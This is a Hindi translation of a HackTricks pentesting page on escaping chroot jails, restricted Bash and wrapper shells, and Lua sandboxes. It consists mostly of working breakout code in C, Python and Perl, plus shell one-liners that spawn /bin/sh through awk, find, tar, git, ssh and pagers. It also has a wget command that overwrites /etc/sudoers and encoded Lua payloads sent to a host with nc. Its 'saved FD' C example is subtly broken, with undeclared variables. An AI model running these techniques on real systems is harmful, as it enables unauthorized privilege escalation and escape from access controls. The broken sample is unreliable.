# <span class="translation-source-anchor" id="jails-से-बाहर-निकलना"></span><span class="translation-source-anchor" id="escaping-from-jails"></span>जेल से बाहर निकलना

{{#include ../../banners/hacktricks-training.md}}

## **GTFOBins**

**खोजें** [**https://gtfobins.github.io/**](https://gtfobins.github.io) **देखें कि क्या आप "Shell" गुण वाले किसी बाइनरी को निष्पादित कर सकते हैं**

## <span class="translation-source-anchor" id="chroot-escapes"></span>Chroot से बाहर निकलना

[विकिपीडिया](https://en.wikipedia.org/wiki/Chroot#Limitations) से: chroot तंत्र का उद्देश्य जानबूझकर छेड़छाड़ से **बचाव करना नहीं है** , जब ऐसा करने वाले **विशेषाधिकार प्राप्त** (**रूट**) **उपयोगकर्ता** हों। अधिकांश सिस्टमों में, chroot संदर्भ ठीक से एक-दूसरे पर लागू नहीं होते और पर्याप्त विशेषाधिकार वाले chroot किए गए प्रोग्राम **बाहर निकलने के लिए दूसरा chroot कर सकते हैं**।\
आमतौर पर, इससे बाहर निकलने के लिए आपको chroot के भीतर रूट होना पड़ता है।<sup>[[4]](#references)</sup>

> [!TIP]
> निम्नलिखित स्थितियों का दुरुपयोग करके `chroot` से बाहर निकलने के लिए [**chw00t**](https://github.com/earthquake/chw00t) **टूल** बनाया गया था।<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="root--cwd"></span>रूट + CWD

> [!WARNING]
> अगर आप chroot के भीतर **रूट** हैं, तो **एक और chroot** **बनाकर उससे बाहर निकल सकते हैं**। ऐसा इसलिए है क्योंकि (Linux में) दो chroot एक साथ मौजूद नहीं हो सकते। इसलिए, यदि आप एक फ़ोल्डर बनाते हैं और फिर उस नए फ़ोल्डर पर **नया chroot बनाते हैं** , जबकि **आप उसके बाहर हों**, तो आप अब **नए chroot के बाहर** होंगे और इसलिए फ़ाइल सिस्टम में होंगे।
>
> ऐसा आमतौर पर इसलिए होता है क्योंकि chroot आपकी कार्यशील डायरेक्टरी को बताई गई डायरेक्टरी में नहीं ले जाता, इसलिए आप chroot बना सकते हैं लेकिन उसके बाहर रह सकते हैं।<sup>[[4]](#references)[[5]](#references)</sup>

आमतौर पर आपको chroot जेल के भीतर `chroot` बाइनरी नहीं मिलेगी, लेकिन आप बाइनरी को **कंपाइल, अपलोड और निष्पादित** कर सकते हैं:

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("chroot-dir", 0755);
    chroot("chroot-dir");
    for(int i = 0; i < 1000; i++) {
        chdir("..");
    }
    chroot(".");
    system("/bin/bash");
}
```

</details>

<details>

<summary>Python</summary>

```python
#!/usr/bin/python
import os
os.mkdir("chroot-dir")
os.chroot("chroot-dir")
for i in range(1000):
    os.chdir("..")
os.chroot(".")
os.system("/bin/bash")
```

</details>

<details>

<summary>Perl</summary>

```perl
#!/usr/bin/perl
mkdir "chroot-dir";
chroot "chroot-dir";
foreach my $i (0..1000) {
    chdir ".."
}
chroot ".";
system("/bin/bash");
```

</details>

### <span class="translation-source-anchor" id="root--saved-fd"></span>रूट + सहेजा गया FD

> [!WARNING]
> यह पिछले मामले जैसा है, लेकिन इस मामले में **हमलावर मौजूदा डायरेक्टरी का फ़ाइल डिस्क्रिप्टर संग्रहीत करता है** और फिर **एक नए फ़ोल्डर में chroot बनाता है**। अंत में, चूंकि उसके पास chroot के **बाहर** मौजूद उस **FD** तक **पहुँच** है, वह उस तक पहुँचता है और **बाहर निकल जाता है**।<sup>[[4]](#references)[[5]](#references)</sup>

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("tmpdir", 0755);
    dir_fd = open(".", O_RDONLY);
    if(chroot("tmpdir")){
        perror("chroot");
    }
    fchdir(dir_fd);
    close(dir_fd);
    for(x = 0; x < 1000; x++) chdir("..");
    chroot(".");
}
```

</details>

### <span class="translation-source-anchor" id="root--fork--uds-unix-domain-sockets"></span>रूट + Fork + UDS (Unix Domain Sockets)

> [!WARNING]
> FD को Unix Domain Sockets के ज़रिए भेजा जा सकता है, इसलिए:
>
> - एक चाइल्ड प्रोसेस बनाएँ (fork)
> - UDS बनाएँ ताकि पैरेंट और चाइल्ड आपस में बात कर सकें
> - अलग फ़ोल्डर में चाइल्ड प्रोसेस में chroot चलाएँ
> - पैरेंट प्रोसेस में, ऐसे फ़ोल्डर का FD बनाएँ जो नए चाइल्ड प्रोसेस के chroot के बाहर हो
> - उस FD को UDS के ज़रिए चाइल्ड प्रोसेस तक पहुँचाएँ
> - चाइल्ड प्रोसेस उस FD पर chdir करता है, और चूँकि यह उसके chroot के बाहर है, वह जेल से बाहर निकल जाएगा।<sup>[[5]](#references)[[6]](#references)</sup>

### Root + Mount

> [!WARNING]
>
> - रूट डिवाइस (/) को chroot के अंदर किसी डायरेक्टरी में माउंट करना
> - उस डायरेक्टरी में chroot करना
>
> Linux में यह संभव है।<sup>[[5]](#references)</sup>

### Root + /proc

> [!WARNING]
>
> - procfs को chroot के अंदर किसी डायरेक्टरी में माउंट करें (अगर यह पहले से माउंट न हो)
> - ऐसा PID खोजें जिसकी root/cwd एंट्री अलग हो, जैसे: /proc/1/root
> - उस एंट्री में chroot करें।<sup>[[4]](#references)[[5]](#references)[[7]](#references)</sup>

### Root(?) + Fork

> [!WARNING]
>
> - एक fork (चाइल्ड प्रोसेस) बनाएँ और फ़ाइल सिस्टम में अधिक गहराई वाले किसी अलग फ़ोल्डर में chroot करके उस पर CD करें
> - पैरेंट प्रोसेस से, उस फ़ोल्डर को जहाँ चाइल्ड प्रोसेस है, बच्चों के chroot से पहले वाले फ़ोल्डर में ले जाएँ
> - यह चाइल्ड प्रोसेस खुद को chroot के बाहर पाएगा।<sup>[[5]](#references)</sup>

### ptrace

> [!WARNING]
>
> - कोई प्रोसेस `ptrace` से जुड़ सकता है या नहीं, यह क्रेडेंशियल, क्षमताओं और Yama जैसे सक्षम सुरक्षा मॉड्यूल पर निर्भर करता है; इसलिए सिस्टम नीति के कारण समान उपयोगकर्ता की डिबगिंग भी प्रतिबंधित हो सकती है।<sup>[[8]](#references)</sup>
> - अगर जुड़ने की अनुमति हो, तो आप किसी प्रोसेस में ptrace के ज़रिए प्रवेश करके उसके भीतर शेलकोड चला सकते हैं ([यह उदाहरण देखें](../interesting-files-permissions/linux-capabilities.md#cap_sys_ptrace))।<sup>[[5]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="bash-jails"></span>Bash जेल

### <span class="translation-source-anchor" id="enumeration"></span>गणना

जेल के बारे में जानकारी प्राप्त करें:

```bash
echo $0
echo $SHELL
echo $PATH
env
export
pwd
set -o
compgen -c | sort -u
enable -a
type -a bash sh rbash ssh vi vim less more man awk find tar zip git scp script 2>/dev/null
```

### <span class="translation-source-anchor" id="path-को-modify-करें"></span><span class="translation-source-anchor" id="modify-path"></span>PATH संशोधित करें

जाँचें कि क्या आप PATH एनवायरनमेंट वेरिएबल संशोधित कर सकते हैं।<sup>[[2]](#references)</sup>

```bash
echo $PATH #See the path of the executables that you can use
PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin #Try to change the path
echo /home/* #List directory
```

### <span class="translation-source-anchor" id="using-vim"></span>vim का उपयोग

यदि Vim उपलब्ध है, तो उसका `shell` विकल्प ऐसे शेल पर सेट करें जिसे आप चला सकें और `:shell` चलाएँ।<sup>[[10]](#references)</sup>

```bash
:set shell=/bin/sh
:shell
```

### <span class="translation-source-anchor" id="pagers-और-help-viewers"></span><span class="translation-source-anchor" id="pagers-and-help-viewers"></span>पेजर और सहायता दर्शक

कई प्रतिबंधित परिवेशों में अब भी **पेजर** या **सहायता दर्शक** उपलब्ध होते हैं। आम तौर पर इनका दुरुपयोग करना `PATH` को फिर से बनाने की कोशिश करने से तेज़ होता है।

```bash
less /etc/hosts
!/bin/sh

man man
!/bin/sh

man '-H/bin/sh #' man
```

यदि `git` उपलब्ध है, तो उसका `--paginate` विकल्प आउटपुट को `less` या `$PAGER` पर भेजता है, जो पेजर से बाहर निकलने का तरीका उपलब्ध होने पर उपयोगी है।<sup>[[9]](#references)</sup>

```bash
PAGER='/bin/sh -c "exec sh 0<&1"' git -p help
# Or: git help config
# Then inside the pager: !/bin/sh
```

### <span class="translation-source-anchor" id="common-gtfobins-one-liners"></span>GTFOBins की आम वन-लाइनर कमांड

जब आपको पता चल जाए कि कौन-सी बाइनरी उपलब्ध हैं, तो पहले उन स्पष्ट कमांडों को आज़माएँ जो शेल शुरू करती हैं:

```bash
awk 'BEGIN {system("/bin/sh")}'
find . -exec /bin/sh \; -quit
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
zip /tmp/zip.zip /etc/hosts -T --unzip-command='sh -c /bin/sh'
script /dev/null -c bash
ssh localhost /bin/sh
```

यदि आप किसी अनुमत कमांड को स्वतंत्र रूप से चलाने के बजाय उसमें केवल **आर्ग्युमेंट डाल** सकते हैं, तो **GTFOArgs** भी देखें।<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="script-बनाएं"></span><span class="translation-source-anchor" id="create-script"></span>स्क्रिप्ट बनाएँ

जाँचें कि क्या आप ऐसी निष्पादन योग्य फ़ाइल बना सकते हैं जिसकी सामग्री _/bin/bash_ हो

```bash
red /bin/bash
> w wx/path #Write /bin/bash in a writable and executable path
```

### <span class="translation-source-anchor" id="get-bash-from-ssh"></span>SSH से Bash प्राप्त करें

यदि आप SSH के ज़रिए पहुँच रहे हैं, तो अक्सर सर्वर से प्रतिबंधित लॉगिन शेल के बजाय कोई **दूसरा प्रोग्राम** चलाने के लिए कह सकते हैं।<sup>[[14]](#references)</sup>

```bash
ssh -t user@<IP> bash # Get directly an interactive shell
ssh user@<IP> -t "/bin/sh"
ssh user@<IP> -t "bash --noprofile -i"
ssh user@<IP> -t "() { :; }; sh -i "
```

यदि `ssh` उन कुछ स्थानीय रूप से अनुमत बाइनरी में से एक है, तो याद रखें कि इसका दुरुपयोग **GTFOBin** के रूप में भी किया जा सकता है; इसके `LocalCommand` और `ProxyCommand` विकल्प स्थानीय रूप से कॉन्फ़िगर किए गए सहायक कमांड चलाते हैं।<sup>[[14]](#references)[[15]](#references)</sup>

```bash
ssh localhost /bin/sh
ssh -o PermitLocalCommand=yes -o LocalCommand=/bin/sh localhost
ssh -o ProxyCommand=';/bin/sh 0<&2 1>&2' x
```

### <span class="translation-source-anchor" id="declare"></span>घोषित करें

Bash में, nameref असाइनमेंट को किसी दूसरे वेरिएबल पर भेजता है, जबकि `BASH_CMDS` में कोई एलिमेंट जोड़ने से वह कमांड Bash की आंतरिक कमांड हैश तालिका में जुड़ जाती है।<sup>[[11]](#references)[[12]](#references)</sup>

```bash
declare -n PATH; export PATH=/bin;bash -i

BASH_CMDS[shell]=/bin/bash;shell -i
```

### Wget

Wget का `-O` विकल्प डाउनलोड की गई सामग्री को निर्दिष्ट आउटपुट फ़ाइल में लिखता है; यदि उस पथ पर लिखने की अनुमति है, तो इससे `/etc/sudoers` जैसी फ़ाइल ओवरराइट हो सकती है।<sup>[[13]](#references)</sup>

```bash
wget http://127.0.0.1:8080/sudoers -O /etc/sudoers
```

### <span class="translation-source-anchor" id="restricted-shell-wrappers-git-shell-rssh-lshell"></span>प्रतिबंधित शेल रैपर (`git-shell`, `rssh`, `lshell`)

कुछ परिवेश आपको सीधे `rbash` में नहीं, बल्कि `git-shell`, `rssh` या `lshell` जैसे **रैपर** में ले जाते हैं:

- `git-shell` केवल सर्वर-साइड Git कमांड और `~/git-shell-commands/` के भीतर मौजूद कमांड स्वीकार करता है। यदि वह डायरेक्टरी मौजूद है, तो अनुमत कस्टम कार्रवाइयों की सूची देखने के लिए `help` चलाएँ। यदि आप वहाँ **लिख** सकते हैं, तो उस डायरेक्टरी में रखी गई कोई भी निष्पादन योग्य फ़ाइल पहुँच योग्य हो जाती है।<sup>[[3]](#references)</sup>
- `rssh` / `lshell` आम तौर पर केवल `scp`, `sftp`, `rsync` या Git-शैली के ऑपरेशन की अनुमति देते हैं। ऐसे मामलों में पहले **फ़ाइल लिखने के तरीके** पर ध्यान दें: `authorized_keys`, कोई शेल स्टार्टअप फ़ाइल या सहायक स्क्रिप्ट किसी लिखने योग्य स्थान पर अपलोड करें, फिर `ssh -t ...` के साथ दोबारा कनेक्ट करें।
- यदि रैपर केवल कमांड लाइन को फ़िल्टर करता है, तो उपलब्ध बाइनरी की सूची बनाएँ और फिर **GTFOBins / GTFOArgs** पर लौटें।

### <span class="translation-source-anchor" id="other-tricks"></span>अन्य तरकीबें

यह भी देखें:

- [**Fireshell Security - प्रतिबंधित Linux शेल से बाहर निकलने की तकनीकें**](https://fireshellsecurity.team/restricted-linux-shell-escaping-techniques/)
- [**SANS - प्रतिबंधित Linux शेल से बाहर निकलना**](https://www.sans.org/blog/escaping-restricted-linux-shells)
- [**GTFOBins**](https://gtfobins.org/)
- [**GTFOArgs**](https://gtfoargs.github.io/)

**यह पृष्ठ भी दिलचस्प हो सकता है:**

{{#ref}}
../linux-basics/bypass-linux-restrictions/
{{#endref}}

## <span class="translation-source-anchor" id="python-jails"></span>Python जेल

Python जेल से बाहर निकलने की तरकीबें इस पृष्ठ पर हैं:


{{#ref}}
../../generic-methodologies-and-resources/python/bypass-python-sandboxes/
{{#endref}}

## <span class="translation-source-anchor" id="lua-jails"></span>Lua जेल

इस पृष्ठ पर आप उन ग्लोबल फ़ंक्शनों को देख सकते हैं जिनका उपयोग आप Lua के अंदर कर सकते हैं: [https://www.gammon.com.au/scripts/doc.php?general=lua_base](https://www.gammon.com.au/scripts/doc.php?general=lua_base).<sup>[[16]](#references)</sup>

जब उपलब्ध हों, तो मानक `load`, `string.char` और `os.execute` फ़ंक्शन इस चंक को बना और चला सकते हैं।<sup>[[16]](#references)</sup>

```bash
load(string.char(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))()
```

डॉट सिंटैक्स के बजाय `rawget` से भी टेबल फ़ंक्शन प्राप्त किया जा सकता है।<sup>[[16]](#references)</sup>

```bash
print(string.char(0x41, 0x42))
print(rawget(string, "char")(0x41, 0x42))
```

लाइब्रेरी टेबल की गणना करने के लिए `pairs` का उपयोग करें।<sup>[[16]](#references)</sup>

```bash
for k,v in pairs(string) do print(k,v) end
```

`pairs` जिस क्रम में टेबल इंडेक्स की गणना करता है, वह निर्दिष्ट नहीं है, इसलिए किसी खास फ़ंक्शन के सबसे पहले आने पर भरोसा न करें। अगर आपको किसी एक विशिष्ट फ़ंक्शन को चलाना है, तो अलग-अलग Lua वातावरण लोड करके और लाइब्रेरी का पहला फ़ंक्शन कॉल करके ब्रूट फ़ोर्स हमला किया जा सकता है।<sup>[[16]](#references)</sup>

```bash
#In this scenario you could BF the victim that is generating a new lua environment
#for every interaction with the following line and when you are lucky
#the char function is going to be executed
for k,chr in pairs(string) do print(chr(0x6f,0x73,0x2e,0x65,0x78)) end

#This attack from a CTF can be used to try to chain the function execute from "os" library
#and "char" from string library, and the use both to execute a command
for i in seq 1000; do echo "for k1,chr in pairs(string) do for k2,exec in pairs(os) do print(k1,k2) print(exec(chr(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))) break end break end" | nc 10.10.10.10 10006 | grep -A5 "Code: char"; done
```

**इंटरैक्टिव Lua शेल पाएँ**: यदि आप सीमित Lua शेल के भीतर हैं, तो `debug.debug()` कॉल करके एक नया Lua शेल (और उम्मीद है, बिना सीमाओं वाला) प्राप्त कर सकते हैं। इससे इंटरैक्टिव मोड शुरू होता है।<sup>[[16]](#references)</sup>

```bash
debug.debug()
```

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Chw00t: विभिन्न Chroot समाधानों से बाहर कैसे निकलें (Bucsay Balazs, DeepSec वार्ता और स्लाइड)](https://www.youtube.com/watch?v=UO618TeyCWo)
- [2] [GNU Bash संदर्भ पुस्तिका – प्रतिबंधित शेल](https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html)
- [3] [git-shell – Git Documentation](https://git-scm.com/docs/git-shell)
- [4] [chroot(2) – Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man2/chroot.2.html)
- [5] [chw00t – chroot से बाहर निकलने का टूल](https://github.com/earthquake/chw00t)
- [6] [unix(7) – Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man7/unix.7.html)
- [7] [proc_pid_root(5) – Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man5/proc_pid_root.5.html)
- [8] [ptrace(2) – Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man2/ptrace.2.html)
- [9] [git – Git Documentation](https://git-scm.com/docs/git)
- [10] [:shell – Vim दस्तावेज़](https://vimhelp.org/various.txt.html#%3Ashell)
- [11] [Bash अंतर्निहित कमांड – GNU Bash संदर्भ पुस्तिका](https://www.gnu.org/software/bash/manual/html_node/Bash-Builtins.html)
- [12] [Bash चर – GNU Bash संदर्भ पुस्तिका](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [13] [GNU Wget पुस्तिका](https://www.gnu.org/software/wget/manual/wget.html)
- [14] [ssh(1) – OpenBSD मैनुअल पृष्ठ](https://man.openbsd.org/ssh)
- [15] [ssh_config(5) – OpenBSD मैनुअल पृष्ठ](https://man.openbsd.org/ssh_config)
- [16] [Lua 5.4 संदर्भ पुस्तिका](https://www.lua.org/manual/5.4/manual.html)
- [17] [GTFOArgs: आर्ग्युमेंट इंजेक्शन एक्सप्लॉइटेशन वेक्टर सूची](https://gtfoargs.github.io/)

{{#include ../../banners/hacktricks-training.md}}
